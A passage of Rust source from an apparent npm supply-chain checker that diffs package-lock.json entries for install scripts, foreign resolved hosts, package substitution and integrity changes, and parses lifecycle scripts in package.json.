            acc.record(Rule::LockDelete, Change::Removed, input.rel_path.as_str());
            return acc.finish(Proof::NotApplicable);
        }
        OpKind::Rename => acc.note(Rule::LockDelete, "lockfile moved to a new location"),
        _ => {}
    }
    let Some(post_bytes) = input.post_bytes else {
        return acc.finish(Proof::NotApplicable);
    };
    let post = match parse_object(post_bytes, input.limits) {
        Ok(map) => map,
        Err(err) => {
            acc.note(Rule::LockParse, err);
            return acc.finish(Proof::Ineligible);
        }
    };
    let (pre, base_ok) = match input.pre_bytes {
        None => {
            acc.note(Rule::LockNew, "no host pre-image");
            (Map::new(), false)
        }
        Some(bytes) => match parse_object(bytes, input.limits) {
            Ok(map) => (map, true),
            Err(err) => {
                acc.note(Rule::LockPreParse, err);
                (Map::new(), false)
            }
        },
    };

    let post_ver = post.get("lockfileVersion").and_then(Value::as_u64);
    let pre_ver = pre.get("lockfileVersion").and_then(Value::as_u64);
    match post_ver {
        Some(1..=3) => {}
        _ => acc.note(Rule::LockSchema, "missing or unsupported lockfileVersion"),
    }
    if base_ok && pre_ver != post_ver {
        acc.note(
            Rule::LockSchema,
            format!(
                "lockfileVersion changed from {} to {}",
                pre_ver.map_or_else(|| "none".to_owned(), |v| v.to_string()),
                post_ver.map_or_else(|| "none".to_owned(), |v| v.to_string())
            ),
        );
    }
    if base_ok && post_ver == Some(1) {
        acc.note(
            Rule::LockSchema,
            "lockfileVersion 1 cannot be positively proven benign",
        );
    }

    let ctx = LockCtx {
        allowed_hosts: &input.policy.lockfiles.allowed_npm_hosts,
    };
    for key in union_keys(&pre, &post) {
        let old = pre.get(key);
        let new = post.get(key);
        if old == new {
            continue;
        }
        match key.as_str() {
            "lockfileVersion" => {}
            "name" | "version" => match new {
                None | Some(Value::String(_)) => acc.benign(key.as_str()),
                Some(_) => acc.record(Rule::LockUnknownField, change_of(old, new), key.as_str()),
            },
            "requires" => match new {
                None | Some(Value::Bool(_)) => acc.benign(key.as_str()),
                Some(_) => acc.record(Rule::LockUnknownField, change_of(old, new), key.as_str()),
            },
            "packages" => diff_lock_packages(&ctx, old, new, &mut acc),
            "dependencies" => diff_lock_v1(&ctx, old, new, &mut acc),
            other => acc.record(Rule::LockUnknownField, change_of(old, new), other),
        }
    }

    let eligible = base_ok && matches!(post_ver, Some(2 | 3)) && pre_ver == post_ver;
    acc.finish(if eligible {
        Proof::Eligible
    } else {
        Proof::Ineligible
    })
}

/// Shared lockfile analysis context.
struct LockCtx<'a> {
    allowed_hosts: &'a [String],
}

/// Entry flavor inside a lockfile.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum EntryKind {
    /// `packages[""]` root project entry (mirrors `package.json`).
    Root,
    /// `packages["<workspace folder>"]` local workspace source entry.
    WorkspaceFolder,
    /// `packages["node_modules/..."]` installed package entry.
    Installed,
    /// lockfileVersion 1 `dependencies` entry (always an installed package).
    LegacyV1,
}

/// Compares the `packages` map of lockfileVersion 2/3.
fn diff_lock_packages(ctx: &LockCtx<'_>, old: Option<&Value>, new: Option<&Value>, acc: &mut Acc) {
    let empty = Map::new();
    let pre = old.and_then(Value::as_object).unwrap_or(&empty);
    let post = match new {
        None => {
            acc.note(Rule::LockSchema, "'packages' section removed");
            return;
        }
        Some(Value::Object(map)) => map,
        Some(_) => {
            acc.note(Rule::LockParse, "'packages' is not a JSON object");
            return;
        }
    };
    for key in union_keys(pre, post) {
        let a = pre.get(key);
        let b = post.get(key);
        if a == b {
            continue;
        }
        let label = if key.is_empty() {
            "packages[\"\"]".to_owned()
        } else {
            format!("packages[\"{key}\"]")
        };
        let Some(new_entry) = b else {
            acc.benign(format!("{label} (removed)"));
            continue;
        };
        let kind = if key.is_empty() {
            EntryKind::Root
        } else if key.starts_with("node_modules/") || key.contains("/node_modules/") {
            EntryKind::Installed
        } else {
            EntryKind::WorkspaceFolder
        };
        if !key.is_empty() && !is_safe_lock_path(key) {
            acc.record(Rule::LockPath, change_of(a, b), label.clone());
        }
        let key_name = key
            .rfind("node_modules/")
            .and_then(|i| key.get(i + "node_modules/".len()..));
        check_lock_entry(ctx, kind, &label, key_name, a, new_entry, acc);
    }
}

/// Compares the legacy (lockfileVersion 1, also mirrored in v2) nested `dependencies` tree.
fn diff_lock_v1(ctx: &LockCtx<'_>, old: Option<&Value>, new: Option<&Value>, acc: &mut Acc) {
    let post_map = match new {
        None => {
            // Dropping the legacy mirror (v2 -> v3 style) removes entries only.
            acc.benign("dependencies (removed)");
            return;
        }
        Some(Value::Object(map)) => map,
        Some(_) => {
            acc.note(Rule::LockParse, "'dependencies' is not a JSON object");
            return;
        }
    };
    let mut pre_flat = BTreeMap::new();
    if let Some(Value::Object(map)) = old {
        flatten_v1(map, "", &mut pre_flat);
    }
    let mut post_flat = BTreeMap::new();
    flatten_v1(post_map, "", &mut post_flat);

    let keys: BTreeSet<&String> = pre_flat.keys().chain(post_flat.keys()).collect();
    for key in keys {
        let a = pre_flat.get(key).copied();
        let b = post_flat.get(key).copied();
        let label = format!("dependencies[\"{key}\"]");
        let Some(new_entry) = b else {
            acc.benign(format!("{label} (removed)"));
            continue;
        };
        if a.is_some_and(|a| v1_entry_eq(a, new_entry)) {
            continue;
        }
        let name = key.rsplit_once('/').map_or(key.as_str(), |(_, n)| n);
        let leaf_name = name_from_v1_path(key).unwrap_or(name);
        if !is_valid_package_name(leaf_name) {
            acc.record(Rule::LockPath, change_of(a, b), label.clone());
        }
        check_lock_entry(
            ctx,
            EntryKind::LegacyV1,
            &label,
            Some(leaf_name),
            a,
            new_entry,
            acc,
        );
    }
}

/// Extracts the final (possibly scoped) package name from a flattened v1 path.
fn name_from_v1_path(path: &str) -> Option<&str> {
    let mut parts: Vec<&str> = path.split('/').collect();
    let last = parts.pop()?;
    match parts.last() {
        Some(prev) if prev.starts_with('@') => {
            let start = path.len().checked_sub(prev.len() + 1 + last.len())?;
            path.get(start..)
        }
        _ => Some(last),
    }
}

/// Flattens nested v1 `dependencies` into `parent/child` keyed entries.
fn flatten_v1<'a>(
    map: &'a Map<String, Value>,
    prefix: &str,
    out: &mut BTreeMap<String, &'a Value>,
) {
    for (name, value) in map {
        let path = if prefix.is_empty() {
            name.clone()
        } else {
            format!("{prefix}/{name}")
        };
        if let Some(Value::Object(nested)) = value.get("dependencies") {
            flatten_v1(nested, &path, out);
        }
        out.insert(path, value);
    }
}

/// Compares two v1 entries ignoring their nested `dependencies` subtree.
fn v1_entry_eq(a: &Value, b: &Value) -> bool {
    match (a.as_object(), b.as_object()) {
        (Some(x), Some(y)) => {
            let xs = x.iter().filter(|(k, _)| k.as_str() != "dependencies");
            let ys = y.iter().filter(|(k, _)| k.as_str() != "dependencies");
            xs.eq(ys)
        }
        _ => a == b,
    }
}

/// Returns `true` if a `packages` key is a safe relative install path.
fn is_safe_lock_path(key: &str) -> bool {
    !key.starts_with('/')
        && !key.contains('\\')
        && !key.contains(':')
        && !key.chars().any(char::is_control)
        && key
            .split('/')
            .all(|seg| !seg.is_empty() && seg != "." && seg != "..")
}

/// Verifies one added or modified lockfile entry.
///
/// `key_name` is the package name implied by the entry's install path (the text after the last
/// `node_modules/` of a `packages` key, or the leaf name of a v1 `dependencies` path).
fn check_lock_entry(
    ctx: &LockCtx<'_>,
    kind: EntryKind,
    label: &str,
    key_name: Option<&str>,
    old: Option<&Value>,
    new: &Value,
    acc: &mut Acc,
) {
    let flagged_before = acc.flagged_count();
    let change = if old.is_some() {
        Change::Modified
    } else {
        Change::Added
    };
    let Some(entry) = new.as_object() else {
        acc.record(
            Rule::LockParse,
            change,
            format!("{label} (not a JSON object)"),
        );
        return;
    };
    let empty = Map::new();
    let old_entry = old.and_then(Value::as_object).unwrap_or(&empty);

    // Unknown fields.
    for field in union_keys(old_entry, entry) {
        if old_entry.get(field) != entry.get(field)
            && !KNOWN_LOCK_ENTRY_FIELDS.contains(&field.as_str())
        {
            acc.record(
                Rule::LockUnknownField,
                change_of(old_entry.get(field), entry.get(field)),
                format!("{label}.{field}"),
            );
        }
    }

    // Install scripts.
    match entry.get("hasInstallScript") {
        Some(Value::Bool(true)) => {
            if old_entry.get("hasInstallScript") != Some(&Value::Bool(true)) {
                acc.record(Rule::LockInstallScript, change, label);
            }
        }
        None | Some(Value::Bool(false)) => {}
        Some(_) => acc.record(
            Rule::LockUnknownField,
            change,
            format!("{label}.hasInstallScript (non-boolean)"),
        ),
    }

    // Binary links.
    if entry
        .get("bin")
        .is_some_and(|bin| old_entry.get("bin") != Some(bin))
    {
        acc.record(Rule::LockBin, change, format!("{label}.bin"));
    }

    // Declared dependency specs.
    let spec_maps: &[&str] = if kind == EntryKind::LegacyV1 {
        &["requires"]
    } else {
        &[
            "dependencies",
            "devDependencies",
            "optionalDependencies",
            "peerDependencies",
        ]
    };
    for map_key in spec_maps {
        let Some(map_val) = entry.get(*map_key) else {
            continue;
        };
        if old_entry.get(*map_key) == Some(map_val) {
            continue;
        }
        let Some(map) = map_val.as_object() else {
            acc.record(
                Rule::LockUnknownField,
                change,
                format!("{label}.{map_key} (not a JSON object)"),
            );
            continue;
        };
        let old_map = old_entry.get(*map_key).and_then(Value::as_object);
        for (dep, spec) in map {
            if old_map.and_then(|m| m.get(dep)) == Some(spec) {
                continue;
            }
            let dep_label = format!("{label}.{map_key}.{dep}");
            match spec.as_str() {
                Some(s) => match classify_spec(s) {
                    SpecClass::Exotic => {
                        acc.record(
                            Rule::LockExoticSpec,
                            change,
                            label_with_value(&dep_label, s),
                        );
                    }
                    SpecClass::Workspace if kind == EntryKind::Installed => {
                        acc.record(
                            Rule::LockExoticSpec,
                            change,
                            label_with_value(&dep_label, s),
                        );
                    }
                    SpecClass::Semver | SpecClass::Workspace | SpecClass::Other => {}
                },
                None => acc.record(
                    Rule::LockUnknownField,
                    change,
                    format!("{dep_label} (non-string spec)"),
                ),
            }
        }
    }

    // Legacy (`dependencies` section) workspace links are spelled `version: "file:<folder>"`.
    let legacy_local = if kind == EntryKind::LegacyV1 {
        entry
            .get("version")
            .and_then(Value::as_str)
            .and_then(|v| v.strip_prefix("file:"))
            .filter(|path| is_internal_link_target(path))
    } else {
        None
    };

    // Version field.
    if let Some(version) = entry
        .get("version")
        .filter(|v| old_entry.get("version") != Some(*v))
    {
        match version.as_str() {
            Some(v) if is_plain_semver(v) => {}
            Some(v) if legacy_local.is_some() => {
                acc.record(Rule::LockLink, change, label_with_value(label, v));
            }
            Some(v) if classify_spec(v) == SpecClass::Exotic => {
                acc.record(Rule::LockHost, change, label_with_value(label, v));
            }
            _ => acc.record(
                Rule::LockUnknownField,
                change,
                format!("{label}.version (not plain SemVer)"),
            ),
        }
    }

    // Workspace links.
    let is_link = entry.get("link") == Some(&Value::Bool(true));
    if legacy_local.is_some() && !is_link {
        let unexpected_resolved = entry.get("resolved");
        if let Some(resolved) = unexpected_resolved {
            acc.record(
                Rule::LockHost,
                change,
                format!("{label}.resolved (unexpected on local file entry: {resolved})"),
            );
        }
    } else if is_link {
        let resolved = entry.get("resolved").and_then(Value::as_str);
        match resolved {
            Some(path) if is_internal_link_target(path) => {
                acc.record(Rule::LockLink, change, label_with_value(label, path));
            }
            Some(path) => {
                acc.record(
                    Rule::LockExternalLink,
                    change,
                    label_with_value(label, path),
                );
            }
            None => acc.record(
                Rule::LockExternalLink,
                change,
                format!("{label} (link without resolved target)"),
            ),
        }
    } else {
        let registry_like = matches!(kind, EntryKind::Installed | EntryKind::LegacyV1);
        let bundled = entry.get("inBundle") == Some(&Value::Bool(true))
            || entry.get("bundled") == Some(&Value::Bool(true));
        let mut host_ok = false;
        match entry.get("resolved") {
            Some(Value::String(url)) => match check_resolved_url(url, ctx.allowed_hosts) {
                Ok(()) => host_ok = true,
                Err(why) => {
                    acc.record(Rule::LockHost, change, label_with_value(label, url));
                    acc.note(Rule::LockHost, why);
                }
            },
            Some(_) => acc.record(
                Rule::LockHost,
                change,
                format!("{label}.resolved (non-string)"),
            ),
            None => {}
        }
        if registry_like {
            let prior = old.and_then(Value::as_object);
            let identity = IdentityCheck {
                label,
                kind,
                key_name,
                host_ok,
                change,
            };
            identity.run(prior, entry, acc);
            match entry.get("integrity") {
                Some(Value::String(sri)) if is_valid_integrity(sri) => {}
                Some(_) => acc.record(
                    Rule::LockIntegrity,
                    change,
                    format!("{label}.integrity (invalid or weak hash)"),
                ),
                None if old_entry.contains_key("integrity") => acc.record(
                    Rule::LockIntegrity,
                    Change::Removed,
                    format!("{label}.integrity"),
                ),
                None if bundled => {
                    acc.record(
                        Rule::LockUnknownField,
                        change,
                        format!("{label} (bundled dependency without own integrity)"),
                    );
                }
                None => acc.record(
                    Rule::LockIntegrity,
                    change,
                    format!("{label}.integrity (missing)"),
                ),
            }
            if let Some(prior) = prior {
                check_same_version_integrity(label, prior, entry, acc);
            }
        }
    }

    if acc.flagged_count() == flagged_before {
        if change == Change::Added {
            acc.record(Rule::LockNewPkg, Change::Added, label);
        } else {
            acc.benign(label);
        }
    }
}

/// Package identity declared by an installed lockfile entry.
#[derive(Debug, Clone, PartialEq, Eq)]
struct LockIdentity {
    /// Real registry package name (alias target if aliased, otherwise the install-path name).
    name: String,
    /// Alias target name when it differs from the install-path name.
    alias: Option<String>,
    /// Version string pinned by the entry (alias version for v1 `npm:` aliases).
    version: Option<String>,
    /// Structural problem preventing a reliable identity.
    malformed: Option<&'static str>,
}

/// Derives the package identity of an installed (`Installed` / `LegacyV1`) lockfile entry.
fn lock_identity(kind: EntryKind, key_name: &str, entry: &Map<String, Value>) -> LockIdentity {
    let mut id = LockIdentity {
        name: key_name.to_owned(),
        alias: None,
        version: None,
        malformed: None,
    };
    match entry.get("version") {
        None => {}
        Some(Value::String(v)) => id.version = Some(v.clone()),
        Some(_) => id.malformed = Some("non-string version"),
    }
    if kind == EntryKind::LegacyV1 {
        let Some(body) = id.version.as_deref().and_then(|v| v.strip_prefix("npm:")) else {
            return id;
        };
        // `npm:<name>@<version>`; scoped names begin with `@`, so search after byte 0.
        let split = body
            .get(1..)
            .and_then(|rest| rest.find('@'))
            .and_then(|i| Some((body.get(..=i)?, body.get(i + 2..)?)));
        match split {
            Some((name, ver)) if !name.is_empty() && !ver.is_empty() => {
                if name != key_name {
                    id.alias = Some(name.to_owned());
                }
                id.name = name.to_owned();
                id.version = Some(ver.to_owned());
            }
            _ => id.malformed = Some("malformed npm: alias version"),
        }
        return id;
    }
    match entry.get("name") {
        None => {}
        Some(Value::String(name)) => {
            if name != key_name {
                id.alias = Some(name.clone());
            }
            id.name = name.clone();
        }
        Some(_) => id.malformed = Some("non-string name"),
    }
    id
}

/// Returns the exact npm registry tarball path `/<name>/-/<basename>-<version>.tgz`.
fn expected_tarball_path(name: &str, version: &str) -> String {
    let base = name.rsplit('/').next().unwrap_or(name);
    format!("/{name}/-/{base}-{version}.tgz")
}

/// Returns the raw path (including any query or fragment) of an `https://` URL.
fn url_path(url: &str) -> &str {
    let rest = url.get("https://".len()..).unwrap_or("");
    rest.find('/').and_then(|i| rest.get(i..)).unwrap_or("")
}

/// Per-entry context for [`IdentityCheck::run`].
struct IdentityCheck<'a> {
    label: &'a str,
    kind: EntryKind,
    /// Package name implied by the install path.
    key_name: Option<&'a str>,
    /// `true` when `resolved` is an `https` URL on an allowed host.
    host_ok: bool,
    change: Change,
}

impl IdentityCheck<'_> {
    /// Verifies that an installed entry's package name, alias, version, and `resolved` tarball
    /// path are mutually consistent, so `node_modules/lodash` can never silently resolve to a
    /// different registry package (`PS-PKG-LOCK-SUBSTITUTION`).
    fn run(&self, prior: Option<&Map<String, Value>>, entry: &Map<String, Value>, acc: &mut Acc) {
        let (label, change) = (self.label, self.change);
        let Some(key_name) = self.key_name.filter(|n| !n.is_empty()) else {
            acc.record(
                Rule::LockSubstitution,
                change,
                format!("{label} (cannot derive package name from install path)"),
            );
            return;
        };
        let post = lock_identity(self.kind, key_name, entry);
        let pre_alias = prior.and_then(|p| lock_identity(self.kind, key_name, p).alias);
        if post.alias != pre_alias {
            let shown = post.alias.as_deref().unwrap_or("<none>");
            acc.record(
                Rule::LockSubstitution,
                change,
                label_with_value(
                    &format!("{label} (alias name changed or introduced)"),
                    shown,
                ),
            );
        }
        if let Some(why) = post.malformed {
            acc.record(Rule::LockSubstitution, change, format!("{label} ({why})"));
        }
        if !is_valid_package_name(&post.name) {
            acc.record(
                Rule::LockSubstitution,
                change,
                label_with_value(&format!("{label} (invalid package name)"), &post.name),
            );
            return;
        }
        let Some(version) = post.version.as_deref() else {
            if post.malformed.is_none() {
                acc.record(
                    Rule::LockSubstitution,
                    change,
                    format!("{label} (missing version; identity cannot be verified)"),
                );
            }
            return;
        };
        let Some(Value::String(url)) = entry.get("resolved") else {
            return;
        };
        if !self.host_ok {
            // Foreign or malformed hosts are already reported as PS-PKG-LOCK-HOST.
            return;
        }
        if !is_plain_semver(version) {
            acc.record(
                Rule::LockSubstitution,
                change,
                label_with_value(
                    &format!("{label} (tarball path unverifiable for non-SemVer version)"),
                    version,
                ),
            );
            return;
        }
        // Exact comparison: name and version are validated above, so the expected path never
        // contains `..`, `?`, `#`, `%`, or `\`; any such byte in `resolved` is a mismatch.
        let expected = expected_tarball_path(&post.name, version);
        if url_path(url) != expected {
            acc.record(Rule::LockSubstitution, change, label_with_value(label, url));
            acc.note(
                Rule::LockSubstitution,
                label_with_value(
                    &format!("expected resolved path for {}@{version}", post.name),
                    &expected,
                ),
            );
        }
    }
}

/// Flags an `integrity` change on an entry whose `version` or `resolved` URL is unchanged
/// (same-version tarball substitution).
fn check_same_version_integrity(
    label: &str,
    prior: &Map<String, Value>,
    entry: &Map<String, Value>,
    acc: &mut Acc,
) {
    let new_integrity = entry.get("integrity");
    if new_integrity.is_none() || new_integrity == prior.get("integrity") {
        return;
    }
    let same = |field: &str| entry.get(field).is_some() && entry.get(field) == prior.get(field);
    if same("version") || same("resolved") {
        acc.record(
            Rule::LockIntegrity,
            Change::Modified,
            format!("{label}.integrity (changed for an unchanged version/resolved URL)"),
        );
    }
}

/// Returns `true` if a `link: true` target is a relative path inside the workspace.
fn is_internal_link_target(path: &str) -> bool {
    !path.is_empty()
        && !path.starts_with('/')
        && !path.contains('\\')
        && !path.contains(':')
        && !path.chars().any(char::is_control)
        && path.split('/').all(|seg| seg != ".." && !seg.is_empty())
}

/// Strictly validates a `resolved` URL: `https` scheme, no userinfo, no percent-encoded or
/// ported authority (unless explicitly allowed), and an exact case-insensitive host match
/// against `allowed_hosts`.
fn check_resolved_url(url: &str, allowed_hosts: &[String]) -> Result<(), String> {
    if !url.is_ascii() {
        return Err("resolved URL contains non-ASCII characters".to_owned());
    }
    if url.bytes().any(|b| b <= 0x20 || b == 0x7F || b == b'\\') {
        return Err(
            "resolved URL contains whitespace, control, or backslash characters".to_owned(),
        );
    }
    let lower = url.to_ascii_lowercase();
    let Some(rest) = lower.strip_prefix("https://") else {
        return Err("resolved URL scheme is not https".to_owned());
    };
    let end = rest.find(['/', '?', '#']).unwrap_or(rest.len());
    let authority = rest.get(..end).unwrap_or("");
    if authority.is_empty() {
        return Err("resolved URL has an empty host".to_owned());
    }
    if authority.contains('@') {
        return Err("resolved URL contains userinfo ('@') in its authority".to_owned());
    }
    if authority.contains('%') {
        return Err("resolved URL host is percent-encoded".to_owned());
    }
    let allowed = allowed_hosts
        .iter()
        .any(|h| h.trim().to_ascii_lowercase() == authority);
    if allowed {
        Ok(())
    } else {
        Err(format!(
            "resolved host '{authority}' is not in allowed_npm_hosts"
        ))
    }
}

/// Returns `true` for a space-separated SRI list of well-formed `sha512-`/`sha256-` digests.
fn is_valid_integrity(sri: &str) -> bool {
    let mut any = false;
    for token in sri.split_ascii_whitespace() {
        any = true;
        let Some((algo, b64)) = token.split_once('-') else {
            return false;
        };
        let expected_len = match algo {
            "sha512" => 88,
            "sha256" => 44,
            _ => return false,
        };
        if b64.len() != expected_len {
            return false;
        }
        let body = b64.trim_end_matches('=');
        let padding = b64.len() - body.len();
        if padding > 2
            || !body
                .bytes()
                .all(|b| b.is_ascii_alphanumeric() || b == b'+' || b == b'/')
        {
            return false;
        }
    }
    any
}

// ---------------------------------------------------------------------------------------------
// Lifecycle script target extraction (HostRefIndex)
// ---------------------------------------------------------------------------------------------

/// UTF-8 byte order mark tolerated (and stripped) by [`extract_lifecycle_targets_tolerant`].
const UTF8_BOM: [u8; 3] = [0xEF, 0xBB, 0xBF];

/// Result of tolerant lifecycle target extraction from a `package.json` manifest.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub(crate) struct LifecycleExtraction {
    /// Folded relative target paths (files, extensionless stems, or dirs) referenced by lifecycle hooks.
    pub targets: Vec<String>,
    /// `true` when any lifecycle script uses an unknown runner, shell expansion, or opaque command
    /// such that static extraction cannot guarantee completeness (triggers conservative fallback).
    pub opaque_root: bool,
}

/// Script bodies keyed by script name; duplicate keys are unioned instead of overwritten.
#[derive(Debug, Default)]
struct ScriptTable {
    /// Every string value seen for each script name, in document order.
    bodies: BTreeMap<String, Vec<String>>,
    /// Script names that had at least one non-string value.
    non_string: BTreeSet<String>,
}

impl ScriptTable {
    fn contains(&self, name: &str) -> bool {
        self.bodies.contains_key(name) || self.non_string.contains(name)
    }

    fn insert(&mut self, name: String, value: Option<String>) {
        match value {
            Some(body) => self.bodies.entry(name).or_default().push(body),
            None => {
                self.non_string.insert(name);
            }
        }
    }
}

/// Extracts workspace-relative script paths referenced by lifecycle scripts in a `package.json`.
///
/// The manifest must be strict JSON (see [`crate::analyzers::json_strict::parse_json_strict`]).
/// Lifecycle commands are analyzed with the shared static shell model (virtual `cd` tracking,
/// `npm`/`yarn`/`pnpm`/`bun` script indirection incl. `pre`/`post` hooks,
/// `run-s`/`run-p`/`npm-run-all`, `concurrently`, `npx`, `sh -c`, and interpreter option
/// parsing). Targets are joined with `manifest_dir_folded`, normalized, folded with
/// [`crate::path::normalize::fold_path`], deduplicated, and sorted. The opaque-command signal is
/// dropped in this strict helper; `HostRefIndex` uses the internal tolerant extractor instead.
///
/// # Errors
///
/// Returns an error if the manifest is not strict JSON, is not an object, or has a non-object
/// `scripts` field (callers must treat the manifest as unparseable and fall back conservatively).
pub fn extract_lifecycle_script_targets(
    manifest_dir_folded: &str,
    bytes: &[u8],
    limits: &Limits,
) -> Result<Vec<String>, String> {
    let root = parse_object(bytes, limits)?;
    let Some(scripts) = root.get("scripts") else {
        return Ok(Vec::new());
    };
    let Value::Object(scripts) = scripts else {
        return Err("'scripts' is not a JSON object".to_owned());
    };
    let mut table = ScriptTable::default();
    for (name, cmd) in scripts {
        table.insert(name.clone(), cmd.as_str().map(str::to_owned));
    }
    Ok(extract_from_table(manifest_dir_folded, &table).targets)
}

/// Tolerantly extracts lifecycle script targets from a host `package.json`, stripping an optional
/// leading UTF-8 BOM and unioning duplicate keys so host manifests accepted by npm never drop targets.
///
/// Differences to [`extract_lifecycle_script_targets`]:
/// - a leading UTF-8 BOM is stripped instead of rejected;
/// - duplicate `"scripts"` objects and duplicate script names are **unioned** (every value of
///   every duplicate is analyzed), so npm's last-wins semantics can never hide a target;
/// - `opaque_root` reports whether any reachable lifecycle command could not be resolved
///   completely (shell expansion, `eval`, unknown programs/runners, glob script patterns,
///   `cd` outside the workspace, inline `-e` code, recursion limits, non-string scripts).
///
/// Size (`limits.max_manifest_bytes`) and nesting depth (`limits.max_json_depth`) are enforced
/// before/while parsing.
///
/// # Errors
///
/// Returns an error for oversized input, invalid UTF-8, invalid JSON, trailing data, excessive
/// nesting, a non-object root, or a non-object `scripts` value.
pub(crate) fn extract_lifecycle_targets_tolerant(
    manifest_dir_folded: &str,
    bytes: &[u8],
    limits: &Limits,
) -> Result<LifecycleExtraction, String> {
    if bytes.len() > limits.max_manifest_bytes {
        return Err(format!(
            "JSON document size {} exceeds max_manifest_bytes {}",
            bytes.len(),
            limits.max_manifest_bytes
        ));
    }
    let body = bytes.strip_prefix(&UTF8_BOM[..]).unwrap_or(bytes);
    let text =
        std::str::from_utf8(body).map_err(|e| format!("JSON document is not valid UTF-8: {e}"))?;
    let mut de = serde_json::Deserializer::from_str(text);
    let seed = TolerantRootSeed(SkipSeed {
        depth: 0,
        max_depth: limits.max_json_depth,
    });
    let manifest = seed
        .deserialize(&mut de)
        .map_err(|e| format!("invalid JSON: {e}"))?;
    de.end()
        .map_err(|e| format!("trailing data after JSON value: {e}"))?;
    if manifest.scripts_non_object {
        return Err("'scripts' is not a JSON object".to_owned());
    }
    Ok(extract_from_table(manifest_dir_folded, &manifest.table))
}

// ----- tolerant JSON model ---------------------------------------------------------------------

/// Depth-bounded seed that consumes and discards exactly one JSON value.
#[derive(Clone, Copy)]
struct SkipSeed {
    /// Number of enclosing arrays/objects around the value being parsed.
    depth: usize,
    /// Maximum permitted number of nested arrays/objects.
    max_depth: usize,
}

impl SkipSeed {
    /// Returns the seed for children of a container, failing if the container exceeds the budget.
    fn child<E: de::Error>(self) -> Result<Self, E> {
        let depth = self.depth.saturating_add(1);
        if depth > self.max_depth {
            return Err(E::custom(format!(
                "JSON nesting depth exceeds max_json_depth {}",
                self.max_depth
            )));
        }
        Ok(Self {
            depth,
            max_depth: self.max_depth,
        })
    }

    fn skip_seq<'de, A: SeqAccess<'de>>(self, mut seq: A) -> Result<(), A::Error> {
        let child = self.child::<A::Error>()?;
        while let Some(()) = seq.next_element_seed(child)? {}
        Ok(())
    }

    fn skip_map<'de, A: MapAccess<'de>>(self, mut map: A) -> Result<(), A::Error> {
        let child = self.child::<A::Error>()?;
        while map.next_key::<de::IgnoredAny>()?.is_some() {
            map.next_value_seed(child)?;
        }
        Ok(())
    }
}

impl<'de> DeserializeSeed<'de> for SkipSeed {
    type Value = ();

    fn deserialize<D: de::Deserializer<'de>>(self, deserializer: D) -> Result<(), D::Error> {
        deserializer.deserialize_any(SkipVisitor(self))
    }
}

/// Visitor discarding any JSON value while enforcing the depth budget.
struct SkipVisitor(SkipSeed);

impl<'de> Visitor<'de> for SkipVisitor {
    type Value = ();

    fn expecting(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.write_str("any JSON value")
    }
    fn visit_bool<E: de::Error>(self, _: bool) -> Result<(), E> {
        Ok(())
    }
    fn visit_i64<E: de::Error>(self, _: i64) -> Result<(), E> {
        Ok(())
    }
    fn visit_u64<E: de::Error>(self, _: u64) -> Result<(), E> {
        Ok(())
    }
    fn visit_f64<E: de::Error>(self, _: f64) -> Result<(), E> {
        Ok(())
    }
    fn visit_str<E: de::Error>(self, _: &str) -> Result<(), E> {
        Ok(())
    }
    fn visit_unit<E: de::Error>(self) -> Result<(), E> {
        Ok(())
    }
    fn visit_none<E: de::Error>(self) -> Result<(), E> {
        Ok(())
    }
    fn visit_seq<A: SeqAccess<'de>>(self, seq: A) -> Result<(), A::Error> {
        self.0.skip_seq(seq)
    }
    fn visit_map<A: MapAccess<'de>>(self, map: A) -> Result<(), A::Error> {
        self.0.skip_map(map)
    }
}

/// Partially parsed manifest: only the (unioned) `scripts` table is retained.
#[derive(Debug, Default)]
struct TolerantManifest {
    table: ScriptTable,
    /// At least one `"scripts"` key held a non-object value.
    scripts_non_object: bool,
}

/// Root seed for [`extract_lifecycle_targets_tolerant`]; requires an object root.
struct TolerantRootSeed(SkipSeed);

impl<'de> DeserializeSeed<'de> for TolerantRootSeed {
    type Value = TolerantManifest;

    fn deserialize<D: de::Deserializer<'de>>(self, d: D) -> Result<TolerantManifest, D::Error> {
        d.deserialize_any(TolerantRootVisitor(self.0))
    }
}

/// Visitor for the manifest root object.
struct TolerantRootVisitor(SkipSeed);

impl<'de> Visitor<'de> for TolerantRootVisitor {
    type Value = TolerantManifest;

    fn expecting(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.write_str("a JSON object (JSON root is not an object)")
    }

    fn visit_map<A: MapAccess<'de>>(self, mut map: A) -> Result<TolerantManifest, A::Error> {
        let child = self.0.child::<A::Error>()?;
        let mut out = TolerantManifest::default();
        while let Some(key) = map.next_key::<String>()? {
            if key == "scripts" {
                match map.next_value_seed(ScriptsSeed(child))? {
                    Some(entries) => {
                        for (name, value) in entries {
                            out.table.insert(name, value);
                        }
                    }
                    None => out.scripts_non_object = true,
                }
            } else {
                map.next_value_seed(child)?;
            }
        }
        Ok(out)
    }
}

/// Seed for a `"scripts"` value: `Some(entries)` for objects (duplicates preserved), `None`
/// for any other JSON type.
struct ScriptsSeed(SkipSeed);

/// Script entries in document order; `None` values mark non-string script bodies.
type ScriptEntries = Vec<(String, Option<String>)>;

impl<'de> DeserializeSeed<'de> for ScriptsSeed {
    type Value = Option<ScriptEntries>;

    fn deserialize<D: de::Deserializer<'de>>(self, d: D) -> Result<Self::Value, D::Error> {
        d.deserialize_any(ScriptsVisitor(self.0))
    }
}

/// Visitor for a `"scripts"` value.
struct ScriptsVisitor(SkipSeed);

impl<'de> Visitor<'de> for ScriptsVisitor {
    type Value = Option<ScriptEntries>;

    fn expecting(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.write_str("a scripts object")
    }
    fn visit_bool<E: de::Error>(self, _: bool) -> Result<Self::Value, E> {
        Ok(None)
    }
    fn visit_i64<E: de::Error>(self, _: i64) -> Result<Self::Value, E> {
        Ok(None)
    }
    fn visit_u64<E: de::Error>(self, _: u64) -> Result<Self::Value, E> {
        Ok(None)
    }
    fn visit_f64<E: de::Error>(self, _: f64) -> Result<Self::Value, E> {
        Ok(None)
    }
    fn visit_str<E: de::Error>(self, _: &str) -> Result<Self::Value, E> {
        Ok(None)
    }
    fn visit_unit<E: de::Error>(self) -> Result<Self::Value, E> {
        Ok(None)
    }
    fn visit_none<E: de::Error>(self) -> Result<Self::Value, E> {
        Ok(None)
    }
    fn visit_seq<A: SeqAccess<'de>>(self, seq: A) -> Result<Self::Value, A::Error> {
